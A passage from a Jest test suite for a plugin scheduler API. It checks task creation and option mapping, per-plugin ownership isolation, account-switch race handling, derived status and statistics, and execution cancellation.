      mockSchedulerDb.getExecution.mockResolvedValue(null)
      mockSchedulerDb.getTaskExecutions.mockResolvedValue([])
      mockSchedulerDb.getFilteredTasks.mockResolvedValue([])
      mockAssertTaskWriteAllowed.mockResolvedValue(undefined)
      engine.createTask.mockImplementation(async (input: Partial<ScheduledTask>) =>
        pluginTask({
          status: input.status ?? "active",
          name: input.name,
          trigger: input.trigger,
          payload: input.payload,
          config: input.config as ScheduledTask["config"],
          createdBy: input.createdBy,
          endAt: input.endAt,
        })
      )
    })

    const schedulerPlugin = () =>
      createMockPlugin({
        manifest: { ...mockManifest, capabilities: ["tools", "scheduler"] },
      })
    const api = () => createPluginContext(schedulerPlugin(), mockManager).scheduler

    it.each(["new", "same"])(
      "T120 keeps a replacement scheduler handler when the previous registration is disposed (%s callback)",
      async (callback) => {
        const { getPluginTaskHandler } =
          await import("@/lib/plugin/scheduler/scheduler-plugin-executor")
        const scheduler = api()
        const original = jest.fn(async () => ({ success: true }))
        const replacement =
          callback === "same" ? original : jest.fn(async () => ({ success: true }))
        const dispose = scheduler.registerHandler("heartbeat", original)
        const remove = scheduler.registerHandler("heartbeat", replacement)
        const current = getPluginTaskHandler("test-plugin:heartbeat")
        try {
          expect(current).toBeDefined()
          await dispose()
          expect(getPluginTaskHandler("test-plugin:heartbeat")).toBe(current)
          expect(scheduler.getHandlers()).toEqual(["heartbeat"])
        } finally {
          await remove()
        }
        expect(getPluginTaskHandler("test-plugin:heartbeat")).toBeUndefined()
        expect(scheduler.getHandlers()).toEqual([])
      }
    )

    const expectedTask = {
      expectedCreatedAt: "2026-07-16T00:00:00.000Z",
      expectedUpdatedAt: "2026-07-16T00:00:00.000Z",
      expectedDefinitionRevision: null,
    }

    it("T006 keeps plugin creation on the account that requested authorization", async () => {
      mockAssertTaskWriteAllowed.mockImplementationOnce(async () => {
        mockHomeEpoch++
      })
      await expect(
        api().createTask({ name: "n", trigger: { type: "interval", seconds: 60 }, handler: "h" })
      ).rejects.toThrow(/account changed/)
      expect(engine.createTask).not.toHaveBeenCalled()
    })

    it("T005 does not send an event to an account selected during the lazy load", async () => {
      const dispatch = api().emitEvent("sync:done")
      mockHomeEpoch++
      await expect(dispatch).rejects.toThrow(/account changed/)
      expect(engine.fireEventTasks).not.toHaveBeenCalled()
    })

    it("T006 never starts an immediate interval in another account after creation", async () => {
      engine.createTask.mockImplementationOnce(async () => {
        mockHomeEpoch++
        return pluginTask()
      })
      engine.runTaskNow.mockResolvedValue(null)
      await api().createTask({
        name: "n",
        trigger: { type: "interval", seconds: 60, startImmediately: true },
        handler: "h",
      })
      await Promise.resolve()
      await Promise.resolve()
      expect(engine.runTaskNow).not.toHaveBeenCalled()
    })

    it.each(["updateTask", "deleteTask", "pauseTask", "resumeTask", "runTaskNow"] as const)(
      "T033 refuses %s after switching accounts while checking ownership",
      async (action) => {
        mockSchedulerDb.getTask.mockImplementationOnce(async () => {
          mockHomeEpoch++
          return pluginTask()
        })
        engine.runTaskNow.mockResolvedValue(execution())
        const scheduler = api()
        const submitted =
          action === "updateTask"
            ? scheduler.updateTask("plugin-task-1", { name: "edit" })
            : scheduler[action]("plugin-task-1")
        await expect(submitted).rejects.toThrow(/account changed/)
        expect(engine[action]).not.toHaveBeenCalled()
      }
    )

    it("T033 binds updates, controls and manual starts to the reviewed incarnation", async () => {
      const task = pluginTask({
        definitionRevision: "owned",
        nextRunAt: new Date("2026-07-17T00:00:00.000Z"),
      })
      const target = { ...expectedTask, expectedDefinitionRevision: "owned" }
      mockSchedulerDb.getTask.mockResolvedValue(task)
      engine.runTaskNow.mockResolvedValue(execution())
      engine.updateTask.mockResolvedValue(task)
      const scheduler = api()
      await scheduler.pauseTask(task.id)
      await scheduler.resumeTask(task.id)
      await scheduler.deleteTask(task.id)
      await scheduler.updateTask(task.id, { name: "edit" })
      await scheduler.runTaskNow(task.id)
      expect(engine.pauseTask).toHaveBeenCalledWith(task.id, target)
      expect(engine.resumeTask).toHaveBeenCalledWith(task.id, target)
      expect(engine.deleteTask).toHaveBeenCalledWith(task.id, target)
      expect(engine.updateTask).toHaveBeenCalledWith(
        task.id,
        { name: "edit" },
        { ...target, source: "plugin" }
      )
      expect(engine.runTaskNow).toHaveBeenCalledWith(
        task.id,
        expect.objectContaining({ ...target, expectedNextRunAt: task.nextRunAt!.toISOString() })
      )
    })

    it.each([
      "getTask",
      "listTasks",
      "getExecution",
      "getExecutions",
      "getLatestExecution",
      "getStatistics",
    ] as const)("T005 reads ownership and %s history in one account snapshot", async (method) => {
      const task = pluginTask({ lastRunAt: new Date() })
      mockSchedulerDb.getFilteredTasks.mockResolvedValue([task])
      mockSchedulerDb.getTask.mockResolvedValue(task)
      mockSchedulerDb.getExecution.mockResolvedValue(execution())
      mockSchedulerDb.getTaskExecutions.mockResolvedValue([execution()])
      const scheduler = api()
      if (method === "listTasks") await scheduler.listTasks()
      else await scheduler[method](method === "getExecution" ? "exec-1" : task.id)
      expect(mockSchedulerDb.readTaskHistory).toHaveBeenCalledTimes(1)
    })

    it("T005 keeps a plugin's history snapshot through concurrent same-ID replacement", async () => {
      const { default: Dexie } = await import("dexie")
      const { createDbTestFixture } = await import("@/lib/db/test-fixture")
      const fixture = createDbTestFixture({ seeded: false })
      await fixture.initialize()
      const { schedulerDb: database } = jest.requireActual<
        typeof import("@/lib/scheduler/scheduler-db")
      >("@/lib/scheduler/scheduler-db")
      const home = database.pinned()
      const useHome = jest.spyOn(mockSchedulerDb, "pinned").mockReturnValue(home)
      let replacement: Promise<void> | undefined
      try {
        const task = pluginTask({ lastRunAt: new Date("2026-07-16T01:00:00.000Z") })
        await home.createTask(task)
        await home.createExecution(execution({ id: "owned", duration: 35 }))
        const scheduler = api()
        await expect(scheduler.getLatestExecution(task.id)).resolves.toMatchObject({ id: "owned" })
        await expect(scheduler.getExecution("owned")).resolves.toMatchObject({ id: "owned" })
        await expect(scheduler.getStatistics(task.id)).resolves.toMatchObject({
          averageDurationMs: 35,
        })
        await expect(scheduler.listTasks()).resolves.toMatchObject([{ id: task.id }])
        const readTask = home.getTask.bind(home)
        jest.spyOn(home, "getTask").mockImplementationOnce(async (id) => {
          const prior = await readTask(id)
          replacement = Dexie.ignoreTransaction(async () => {
            await home.deleteTask(id)
            await home.createTask(pluginTask({ payload: { pluginId: "other", handler: "h" } }))
            await home.createExecution(execution({ id: "foreign" }))
          })
          return prior
        })
        await expect(scheduler.getExecutions(task.id)).resolves.toMatchObject([{ id: "owned" }])
        await replacement
        await expect(home.getExecution("foreign")).resolves.toMatchObject({ taskId: task.id })
        await expect(scheduler.getExecutions(task.id)).resolves.toEqual([])
        await expect(scheduler.getExecution("foreign")).resolves.toBeNull()
      } finally {
        useHome.mockRestore()
        try {
          await replacement
        } finally {
          await fixture.dispose()
        }
      }
    })

    it("T005 discards a history reply after leaving its account", async () => {
      mockSchedulerDb.getTask.mockResolvedValueOnce(pluginTask())
      mockSchedulerDb.getTaskExecutions.mockImplementationOnce(async () => {
        mockHomeEpoch++
        return [execution()]
      })
      await expect(api().getLatestExecution("plugin-task-1")).rejects.toThrow(/account changed/)
    })

    function execution(overrides: Partial<TaskExecution> = {}): TaskExecution {
      return {
        id: "exec-1",
        taskId: "plugin-task-1",
        taskName: "Plugin task",
        taskType: "plugin",
        status: "completed",
        retryAttempt: 0,
        startedAt: new Date("2026-07-16T01:00:00.000Z"),
        logs: [],
        ...overrides,
      }
    }

    it("rejects scheduler calls when the manifest omits the capability", async () => {
      const context = createPluginContext(createMockPlugin(), mockManager)

      await expect(context.scheduler.listTasks()).rejects.toThrow(/scheduler.*capability/i)
      await expect(context.scheduler.emitEvent("x")).rejects.toThrow(/capability/i)
      expect(() => context.scheduler.onExecution(() => undefined)).toThrow(/capability/i)

      expect(mockGetTaskScheduler).not.toHaveBeenCalled()
    })

    describe("createTask", () => {
      it("records a dynamic schedule for rollback when arming and undo both fail", async () => {
        const recordCreatedSchedule = jest.fn()
        const ctx = createPluginContext(schedulerPlugin(), {
          ...mockManager,
          recordCreatedSchedule,
        } as unknown as PluginManager)
        const failure = SchedulerError.taskSavedNotScheduled(
          "saved",
          "tick",
          new Error("arm failed")
        )
        engine.createTask.mockRejectedValueOnce(failure)
        await expect(
          ctx.scheduler.createTask({
            name: "tick",
            handler: "tick",
            trigger: { type: "interval", seconds: 60 },
          })
        ).rejects.toBe(failure)
        expect(recordCreatedSchedule).toHaveBeenCalledWith("test-plugin", "saved")
      })

      it("creates through the live engine, attributed to the plugin and past the write gate", async () => {
        engine.createTask.mockResolvedValueOnce(
          pluginTask({
            payload: { pluginId: "test-plugin", handler: "heartbeat", metadata: { tier: 2 } },
          })
        )

        const created = await api().createTask({
          name: "Plugin task",
          trigger: { type: "interval", seconds: 60 },
          handler: "heartbeat",
        })

        expect(mockAssertTaskWriteAllowed).toHaveBeenCalledWith({
          taskType: "plugin",
          source: "plugin",
          pluginId: "test-plugin",
        })
        expect(engine.createTask).toHaveBeenCalledWith(
          expect.objectContaining({
            name: "Plugin task",
            type: "plugin",
            trigger: { type: "interval", intervalMs: 60_000 },
            payload: expect.objectContaining({ pluginId: "test-plugin", handler: "heartbeat" }),
            createdBy: { kind: "plugin", pluginId: "test-plugin" },
          }),
          { quota: "plugin" }
        )
        expect(created.id).toBe("plugin-task-1")
        expect(created.metadata).toEqual({ tier: 2 })
      })

      it("throws the gate's refusal and creates nothing", async () => {
        mockAssertTaskWriteAllowed.mockRejectedValueOnce(new Error("quota reached"))
        await expect(
          api().createTask({ name: "n", trigger: { type: "interval", seconds: 60 }, handler: "h" })
        ).rejects.toThrow("quota reached")
        expect(engine.createTask).not.toHaveBeenCalled()
      })

      it("maps every execution option onto the scheduler's units", async () => {
        const created = await api().createTask({
          name: "n",
          handler: "h",
          trigger: { type: "cron", expression: "0 9 * * *", timezone: "UTC" },
          timeout: 30,
          retry: { maxAttempts: 2, delaySeconds: 10 },
          overlapPolicy: "queue-all",
          maxQueueSize: 4,
          maxRuns: 9,
          pauseAfterConsecutiveFailures: 3,
          jitterSeconds: 5,
          catchupWindowSeconds: 600,
          runMissedOnStartup: true,
          maxMissedRuns: 2,
          maxRetryDelaySeconds: 120,
          endAt: "2030-01-01T00:00:00.000Z",
        })

        const input = engine.createTask.mock.calls[0][0]
        expect(input.trigger).toEqual({
          type: "cron",
          cronExpression: "0 9 * * *",
          timezone: "UTC",
          jitterMs: 5_000,
        })
        expect(input.config).toEqual(
          expect.objectContaining({
            timeout: 30_000,
            maxRetries: 2,
            retryDelay: 10_000,
            overlapPolicy: "queue-all",
            maxQueueSize: 4,
            maxRuns: 9,
            pauseAfterConsecutiveFailures: 3,
            catchupWindowMs: 600_000,
            runMissedOnStartup: true,
            maxMissedRuns: 2,
            maxRetryDelay: 120_000,
          })
        )
        expect(input.endAt).toEqual(new Date("2030-01-01T00:00:00.000Z"))
        // And the same fields read back on the task.
        expect(created).toMatchObject({
          overlapPolicy: "queue-all",
          maxQueueSize: 4,
          maxRuns: 9,
          pauseAfterConsecutiveFailures: 3,
          jitterSeconds: 5,
          catchupWindowSeconds: 600,
          runMissedOnStartup: true,
          maxMissedRuns: 2,
          maxRetryDelaySeconds: 120,
          retry: { maxAttempts: 2, delaySeconds: 10, backoffMultiplier: 2 },
          timeout: 30,
        })
      })

      it("implements backoffMultiplier 1 as a fixed delay and rejects any other curve", async () => {
        const created = await api().createTask({
          name: "n",
          handler: "h",
          trigger: { type: "interval", seconds: 60 },
          retry: { maxAttempts: 3, delaySeconds: 20, backoffMultiplier: 1 },
        })
        expect(engine.createTask.mock.calls[0][0].config).toEqual(
          expect.objectContaining({ retryDelay: 20_000, maxRetryDelay: 20_000 })
        )
        expect(created.retry?.backoffMultiplier).toBe(1)

        await expect(
          api().createTask({
            name: "n",
            handler: "h",
            trigger: { type: "interval", seconds: 60 },
            retry: { maxAttempts: 3, delaySeconds: 20, backoffMultiplier: 3 },
          })
        ).rejects.toThrow(/backoffMultiplier/)
        await expect(
          api().createTask({
            name: "n",
            handler: "h",
            trigger: { type: "interval", seconds: 60 },
            retry: { maxAttempts: 3, delaySeconds: 20, backoffMultiplier: 1 },
            maxRetryDelaySeconds: 60,
          })
        ).rejects.toThrow(/cannot be combined/)
      })

      it.each([
        [{ type: "interval" }, /trigger.seconds/],
        [{ type: "interval", seconds: 0 }, /trigger.seconds/],
        [{ type: "cron", expression: "  " }, /trigger.expression/],
        [{ type: "once", runAt: "not a date" }, /trigger.runAt/],
        [{ type: "event" }, /trigger.eventType/],
        [{ type: "hourly" }, /unknown trigger type "hourly"/],
        [null, /trigger must be an object/],
      ])("rejects the malformed trigger %j instead of guessing", async (trigger, message) => {
        await expect(
          api().createTask({ name: "n", handler: "h", trigger: trigger as never })
        ).rejects.toThrow(message)
        expect(engine.createTask).not.toHaveBeenCalled()
      })

      it("passes on which outcomes of a completion event run the task", async () => {
        const trigger = {
          type: "event" as const,
          eventType: "agent-team:completed",
          outcomes: ["failure" as const],
        }
        const created = await api().createTask({ name: "n", handler: "h", trigger })
        expect(engine.createTask.mock.calls[0][0].trigger).toEqual(trigger)
        expect(created.trigger).toEqual(trigger)
        for (const outcomes of [[], ["done"], "failure"]) {
          await expect(
            api().createTask({
              name: "n",
              handler: "h",
              trigger: { ...trigger, outcomes: outcomes as never },
            })
          ).rejects.toThrow(/trigger.outcomes must list/)
        }
      })

      it("refuses jitter on a trigger the scheduler does not jitter", async () => {
        await expect(
          api().createTask({
            name: "n",
            handler: "h",
            trigger: { type: "event", eventType: "x" },
            jitterSeconds: 5,
          })
        ).rejects.toThrow(/jitterSeconds only applies/)
      })

      it("requests the immediate first slot through creation and reports the flag back", async () => {
        const created = await api().createTask({
          name: "n",
          handler: "h",
          trigger: { type: "interval", seconds: 60, startImmediately: true },
        })
        expect(engine.createTask).toHaveBeenCalledWith(
          expect.objectContaining({
            status: "active",
            type: "plugin",
            trigger: { type: "interval", intervalMs: 60_000 },
            payload: expect.objectContaining({ startImmediately: true }),
          }),
          { quota: "plugin" }
        )
        expect(engine.runTaskNow).not.toHaveBeenCalled()
        expect(created.trigger).toEqual({ type: "interval", seconds: 60, startImmediately: true })
      })

      it("parks a task created disabled, without starting it", async () => {
        engine.pauseTask.mockResolvedValue(true)
        const created = await api().createTask({
          name: "n",
          handler: "h",
          trigger: { type: "interval", seconds: 60, startImmediately: true },
          enabled: false,
        })
        expect(engine.createTask).toHaveBeenCalledWith(
          expect.objectContaining({ status: "paused" }),
          { quota: "plugin" }
        )
        expect(engine.pauseTask).not.toHaveBeenCalled()
        expect(engine.runTaskNow).not.toHaveBeenCalled()
        expect(created.status).toBe("paused")
      })
    })

    describe("ownership", () => {
      const foreign: Array<[string, Partial<ScheduledTask>]> = [
        ["another plugin's task", { payload: { pluginId: "another-plugin", handler: "h" } }],
        [
          "a non-plugin task whose payload names this plugin",
          { type: "chat", payload: { pluginId: "test-plugin", handler: "h" } },
        ],
        [
          "a task another plugin created",
          { createdBy: { kind: "plugin", pluginId: "another-plugin" } },
        ],
      ]

      it.each(foreign)("refuses %s on every task-scoped method", async (_label, overrides) => {
        mockSchedulerDb.getTask.mockResolvedValue(pluginTask(overrides))
        mockSchedulerDb.getExecution.mockResolvedValue(execution({ status: "running" }))
        const scheduler = api()

        await expect(scheduler.getTask("plugin-task-1")).resolves.toBeNull()
        await expect(scheduler.updateTask("plugin-task-1", { name: "x" })).resolves.toBeNull()
        await expect(scheduler.deleteTask("plugin-task-1")).resolves.toBe(false)
        await expect(scheduler.pauseTask("plugin-task-1")).resolves.toBe(false)
        await expect(scheduler.resumeTask("plugin-task-1")).resolves.toBe(false)
        await expect(scheduler.runTaskNow("plugin-task-1")).rejects.toThrow(/Task not found/)
        await expect(scheduler.cancelExecution("exec-1")).resolves.toBe(false)
        await expect(scheduler.getExecutions("plugin-task-1")).resolves.toEqual([])
        await expect(scheduler.getExecution("exec-1")).resolves.toBeNull()
        await expect(scheduler.getLatestExecution("plugin-task-1")).resolves.toBeNull()
        await expect(scheduler.getStatistics("plugin-task-1")).resolves.toBeNull()

        for (const method of Object.values(engine)) expect(method).not.toHaveBeenCalled()
      })

      it("accepts a legacy manifest row the scheduler attributed to the user", async () => {
        mockSchedulerDb.getTask.mockResolvedValue(pluginTask({ createdBy: { kind: "user" } }))
        await expect(api().getTask("plugin-task-1")).resolves.toMatchObject({
          id: "plugin-task-1",
        })
      })
    })

    describe("reads and status", () => {
      it.each<[string, Partial<ScheduledTask>, string]>([
        ["a healthy active task", {}, "active"],
        ["a task whose last terminal run failed", { consecutiveFailures: 2 }, "error"],
        ["a legacy row with only lastError", { lastError: "boom" }, "error"],
        ["a paused task", { status: "paused" }, "paused"],
        ["an auto-paused task", { status: "paused", lastTerminalReason: "auto-paused" }, "paused"],
        ["a disabled task", { status: "disabled" }, "disabled"],
        [
          "a task that used its maxRuns",
          { status: "expired", lastTerminalReason: "max-runs-reached" },
          "completed",
        ],
        [
          "a once task that ran",
          {
            status: "expired",
            runCount: 1,
            trigger: { type: "once", runAt: new Date("2026-07-16T02:00:00Z") },
          },
          "completed",
        ],
        ["a task past its endAt", { status: "expired", lastTerminalReason: "ended" }, "expired"],
        [
          "a once task whose slot was missed",
          {
            status: "expired",
            runCount: 0,
            trigger: { type: "once", runAt: new Date("2026-07-16T02:00:00Z") },
          },
          "expired",
        ],
      ])("derives the status of %s", async (_label, overrides, status) => {
        mockSchedulerDb.getTask.mockResolvedValue(pluginTask(overrides))
        await expect(api().getTask("plugin-task-1")).resolves.toMatchObject({ status })
      })

      it("filters listTasks on the derived status, handler, errors and page", async () => {
        mockSchedulerDb.getFilteredTasks.mockResolvedValue([
          pluginTask({ id: "ok" }),
          pluginTask({ id: "failing", consecutiveFailures: 1, lastError: "boom" }),
          pluginTask({
            id: "done",
            status: "expired",
            lastTerminalReason: "max-runs-reached",
            payload: { pluginId: "test-plugin", handler: "other" },
          }),
          pluginTask({ id: "foreign", payload: { pluginId: "another-plugin", handler: "h" } }),
        ])
        const scheduler = api()

        const ids = async (filter: Parameters<typeof scheduler.listTasks>[0]) =>
          (await scheduler.listTasks(filter)).map((task) => task.id)

        // `error` and `completed` are not stored values. Filtering the stored
        // column used to drop them and return every task instead.
        await expect(ids({ status: "error" })).resolves.toEqual(["failing"])
        await expect(ids({ status: ["completed", "active"] })).resolves.toEqual(["ok", "done"])
        await expect(ids({ hasErrors: true })).resolves.toEqual(["failing"])
        await expect(ids({ hasErrors: false })).resolves.toEqual(["ok", "done"])
        await expect(ids({ handler: "other" })).resolves.toEqual(["done"])
        await expect(ids({ offset: 1, limit: 1 })).resolves.toEqual(["failing"])
        await expect(ids(undefined)).resolves.toEqual(["ok", "failing", "done"])
        expect(mockSchedulerDb.getFilteredTasks).toHaveBeenCalledWith({
          types: ["plugin"],
          tags: undefined,
          search: undefined,
        })
      })

      it("fills lastResult from the latest settled run, metrics included", async () => {
        mockSchedulerDb.getTask.mockResolvedValue(
          pluginTask({ lastRunAt: new Date("2026-07-16T01:00:00Z") })
        )
        mockSchedulerDb.getTaskExecutions.mockResolvedValue([
          execution({ id: "skipped", status: "skipped" }),
          execution({
            id: "done",
            status: "completed",
            output: { rows: 3 },
            duration: 1200,
            logs: [
              {
                id: "m",
                timestamp: new Date(),
                level: "info",
                message: "Handler metrics",
                data: { kind: "plugin-task-metrics", metrics: { itemsProcessed: 3 } },
              },
            ],
          }),
        ])
        await expect(api().getTask("plugin-task-1")).resolves.toMatchObject({
          lastResult: {
            success: true,
            output: { rows: 3 },
            metrics: { itemsProcessed: 3, duration: 1200 },
          },
        })
      })

      it("reports a stored trigger faithfully, never as an invented interval", async () => {
        mockSchedulerDb.getTask.mockResolvedValue(
          pluginTask({ trigger: { type: "cron" } as ScheduledTask["trigger"] })
        )
        await expect(api().getTask("plugin-task-1")).resolves.toMatchObject({
          trigger: { type: "cron", expression: "" },
        })
      })

      it("maps executions: slot, timeout, skipped, result and the handler's own log data", async () => {
        mockSchedulerDb.getTask.mockResolvedValue(pluginTask())
        const slot = new Date("2026-07-16T00:59:00.000Z")
        mockSchedulerDb.getTaskExecutions.mockResolvedValue([
          execution({
            id: "slow",
            status: "failed",
            terminalReason: "execution-timeout",
            error: "timed out",
            scheduledFor: slot,
            triggerSource: "schedule",
            logs: [
              {
                id: "l",
                timestamp: new Date(),
                level: "warn",
                message: "slow page",
                data: { kind: "plugin-task-log", data: { page: 4 } },
              },
            ],
          }),
          execution({ id: "skip", status: "skipped", terminalReason: "overlap-skipped" }),
        ])

        const [slow, skip] = await api().getExecutions("plugin-task-1", 10)

        expect(mockSchedulerDb.getTaskExecutions).toHaveBeenCalledWith("plugin-task-1", 10)
        expect(slow).toMatchObject({
          status: "timeout",
          scheduledAt: slot,
          triggerSource: "schedule",
          terminalReason: "execution-timeout",
          result: { success: false, error: "timed out" },
          logs: [{ level: "warn", message: "slow page", data: { page: 4 } }],
        })
        expect(skip.status).toBe("skipped")
        expect(skip.result).toBeUndefined()
        // A run with no slot reports its start.
        expect(skip.scheduledAt).toEqual(skip.startedAt)
      })

      it("computes statistics for an owned task", async () => {
        mockSchedulerDb.getTask.mockResolvedValue(
          pluginTask({
            runCount: 5,
            successCount: 3,
            failureCount: 1,
            consecutiveFailures: 1,
            lastError: "boom",
            lastRunAt: new Date("2026-07-16T01:00:00Z"),
            nextRunAt: new Date("2026-07-16T02:00:00Z"),
          })
        )
        mockSchedulerDb.getTaskExecutions.mockResolvedValue([
          execution({ status: "completed", duration: 100 }),
          execution({ status: "failed", duration: 300 }),
          execution({ status: "skipped", duration: 0 }),
        ])
        await expect(api().getStatistics("plugin-task-1")).resolves.toEqual({
          runCount: 5,
          successCount: 3,
          failureCount: 1,
          successRate: 0.75,
          averageDurationMs: 200,
          consecutiveFailures: 1,
          lastRunAt: new Date("2026-07-16T01:00:00Z"),
          nextRunAt: new Date("2026-07-16T02:00:00Z"),
          lastError: "boom",
        })
      })

      it("has no success rate or average before anything settled", async () => {
        mockSchedulerDb.getTask.mockResolvedValue(pluginTask())
        await expect(api().getStatistics("plugin-task-1")).resolves.toMatchObject({
          successRate: null,
          averageDurationMs: null,
          lastRunAt: null,
          nextRunAt: null,
          lastError: null,
        })
      })
    })

    describe("updateTask", () => {
      it("maps the new execution options and trigger without resetting what it omits", async () => {
        mockSchedulerDb.getTask.mockResolvedValue(pluginTask())
        engine.updateTask.mockResolvedValue(pluginTask())

        await api().updateTask("plugin-task-1", {
          trigger: { type: "cron", expression: "*/5 * * * *" },
          jitterSeconds: 2,
          maxRuns: 4,
          endAt: null,
        })

        expect(engine.updateTask).toHaveBeenCalledWith(
          "plugin-task-1",
          {
            trigger: { type: "cron", cronExpression: "*/5 * * * *", jitterMs: 2_000 },
            payload: expect.objectContaining({ startImmediately: false }),
            config: { maxRuns: 4 },
            endAt: null,
          },
          { ...expectedTask, source: "plugin" }
        )
      })

      it("jitters against the stored trigger type when the trigger is not replaced", async () => {
        mockSchedulerDb.getTask.mockResolvedValue(
          pluginTask({ trigger: { type: "event", eventType: "x" } })
        )
        await expect(api().updateTask("plugin-task-1", { jitterSeconds: 3 })).rejects.toThrow(
          /jitterSeconds only applies/
        )
        expect(engine.updateTask).not.toHaveBeenCalled()
      })
    })

    it("pauses owned tasks through the engine so the timing driver is disarmed", async () => {
      mockSchedulerDb.getTask.mockResolvedValue(pluginTask())
      engine.pauseTask.mockResolvedValue(true)

      await expect(api().pauseTask("plugin-task-1")).resolves.toBe(true)

      expect(engine.pauseTask).toHaveBeenCalledWith("plugin-task-1", expectedTask)
    })

    it("resumes and deletes owned tasks through the engine", async () => {
      mockSchedulerDb.getTask.mockResolvedValue(pluginTask())
      engine.resumeTask.mockResolvedValue(true)
      engine.deleteTask.mockResolvedValue(true)
      const scheduler = api()

      await expect(scheduler.resumeTask("plugin-task-1")).resolves.toBe(true)
      await expect(scheduler.deleteTask("plugin-task-1")).resolves.toBe(true)
      expect(engine.deleteTask).toHaveBeenCalledWith("plugin-task-1", expectedTask)
    })

    describe("runTaskNow", () => {
      it("returns the engine's real execution id as soon as the run starts, with args merged", async () => {
        mockSchedulerDb.getTask.mockResolvedValue(
          pluginTask({ payload: { pluginId: "test-plugin", handler: "h", args: { a: 1, b: 1 } } })
        )
        let settle: (row: TaskExecution) => void = () => undefined
        engine.runTaskNow.mockImplementation(
          (_id: string, opts: { onAccepted?: (row: TaskExecution) => void }) => {
            opts.onAccepted?.(execution({ id: "real-exec", status: "running" }))
            return new Promise((resolve) => {
              settle = resolve
            })
          }
        )

        await expect(api().runTaskNow("plugin-task-1", { b: 2 })).resolves.toBe("real-exec")
        expect(engine.runTaskNow).toHaveBeenCalledWith("plugin-task-1", {
          ...expectedTask,
          expectedNextRunAt: null,
          triggerSource: "run-now",
          payload: { args: { a: 1, b: 2 } },
          onAccepted: expect.any(Function),
        })
        // No hand-made row: the engine writes the only one.
        expect(mockSchedulerDb.createExecution).not.toHaveBeenCalled()
        settle(execution({ id: "real-exec" }))
      })

      it("returns the id of a start the overlap policy skipped or buffered", async () => {
        mockSchedulerDb.getTask.mockResolvedValue(pluginTask())
        engine.runTaskNow.mockResolvedValue(execution({ id: "skipped-exec", status: "skipped" }))
        await expect(api().runTaskNow("plugin-task-1")).resolves.toBe("skipped-exec")
        expect(engine.runTaskNow.mock.calls[0][1]).not.toHaveProperty("payload")
      })

      it("throws a descriptive error when the engine no longer has the task", async () => {
        mockSchedulerDb.getTask.mockResolvedValue(pluginTask())
        engine.runTaskNow.mockResolvedValue(null)
        await expect(api().runTaskNow("plugin-task-1")).rejects.toThrow(/could not be started/)
      })

      it("rejects non-object args", async () => {
        mockSchedulerDb.getTask.mockResolvedValue(pluginTask())
        await expect(api().runTaskNow("plugin-task-1", [] as never)).rejects.toThrow(/args/)
      })
    })

    describe("cancelExecution", () => {
      beforeEach(() => {
        mockSchedulerDb.getTask.mockResolvedValue(pluginTask())
      })

      it("cancels through the engine's real cancel path", async () => {
        mockSchedulerDb.getExecution.mockResolvedValue(execution({ status: "running" }))
        engine.cancelExecution.mockResolvedValue({ cancelled: true })
        await expect(api().cancelExecution("exec-1")).resolves.toBe(true)
        expect(engine.cancelExecution).toHaveBeenCalledWith("exec-1", "plugin-task-1", null)
        // No hand-written "cancelled" over a run that was still going.
        expect(mockSchedulerDb.updateExecution).not.toHaveBeenCalled()
      })

      it.each(["task-mismatch", "already-settled", "not-found"])(
        "T108 cannot fall back to another plugin run after %s",
        async (reason) => {
          mockSchedulerDb.getExecution.mockResolvedValue(execution({ status: "running" }))
          engine.cancelExecution.mockResolvedValue({ cancelled: false, reason })
          mockCancelPluginTaskExecution.mockReturnValue(true)
          try {
            await expect(api().cancelExecution("exec-1")).resolves.toBe(false)
            expect(mockCancelPluginTaskExecution).not.toHaveBeenCalled()
          } finally {
            mockCancelPluginTaskExecution.mockReturnValue(false)
          }
        }
      )

      it("T108 does not cancel across an account switch during the lookup", async () => {
        mockSchedulerDb.getExecution.mockResolvedValue(execution({ status: "running" }))
        mockSchedulerDb.getTask.mockImplementationOnce(async () => {
          mockHomeActive.mockReturnValue(false)
          return pluginTask()
        })
        engine.cancelExecution.mockResolvedValue({ cancelled: true })
        try {
          await expect(api().cancelExecution("exec-1")).resolves.toBe(false)
          expect(engine.cancelExecution).not.toHaveBeenCalled()
        } finally {
          mockHomeActive.mockReturnValue(true)
        }
      })
      it("counts a request handed to the owning context as cancelled", async () => {
        mockSchedulerDb.getExecution.mockResolvedValue(execution({ status: "running" }))
        engine.cancelExecution.mockResolvedValue({ cancelled: false, reason: "requested" })
        await expect(api().cancelExecution("exec-1")).resolves.toBe(true)
      })

      it("falls back to the plugin executor for a run only it still holds", async () => {
        mockSchedulerDb.getExecution.mockResolvedValue(
          execution({ status: "running", runRevision: "live" })
        )
        engine.cancelExecution.mockResolvedValue({ cancelled: false, reason: "not-owned-here" })
        mockCancelPluginTaskExecution.mockReturnValueOnce(true)
        await expect(api().cancelExecution("exec-1")).resolves.toBe(true)
        expect(engine.cancelExecution).toHaveBeenCalledWith("exec-1", "plugin-task-1", "live")
        expect(mockCancelPluginTaskExecution).toHaveBeenCalledWith("exec-1", {
          taskId: "plugin-task-1",
          pluginId: "test-plugin",
          runRevision: "live",
        })
      })

      it("answers false for a run nobody can reach", async () => {
        mockSchedulerDb.getExecution.mockResolvedValue(execution({ status: "running" }))
        engine.cancelExecution.mockResolvedValue({ cancelled: false, reason: "not-owned-here" })
        await expect(api().cancelExecution("exec-1")).resolves.toBe(false)
      })

      it("does not touch a settled run", async () => {
        mockSchedulerDb.getExecution.mockResolvedValue(execution({ status: "completed" }))
        await expect(api().cancelExecution("exec-1")).resolves.toBe(false)
        expect(engine.cancelExecution).not.toHaveBeenCalled()
      })

      it("reaches a buffered start, whose owner is read from the engine's queue", async () => {
        engine.getQueuedStartTarget.mockReturnValue({
          taskId: "plugin-task-1",
          runRevision: "queued-run",
        })
        engine.cancelExecution.mockResolvedValue({ cancelled: true })
        await expect(api().cancelExecution("queued")).resolves.toBe(true)
        expect(engine.cancelExecution).toHaveBeenCalledWith("queued", "plugin-task-1", "queued-run")
      })
    })

    describe("emitEvent", () => {
      it("fires only this plugin's own event tasks and returns the count", async () => {
        engine.fireEventTasks.mockResolvedValue(2)
        await expect(api().emitEvent(" sync:done ", { n: 1 })).resolves.toBe(2)

        const [type, source, payload, options] = engine.fireEventTasks.mock.calls[0]
        expect([type, source, payload]).toEqual(["sync:done", "plugin:test-plugin", { n: 1 }])
        const filter = (options as { filter: (task: ScheduledTask) => boolean }).filter
        expect(filter(pluginTask())).toBe(true)
        expect(filter(pluginTask({ payload: { pluginId: "another-plugin", handler: "h" } }))).toBe(
          false
        )
        // The user's own event task is never fired from here.
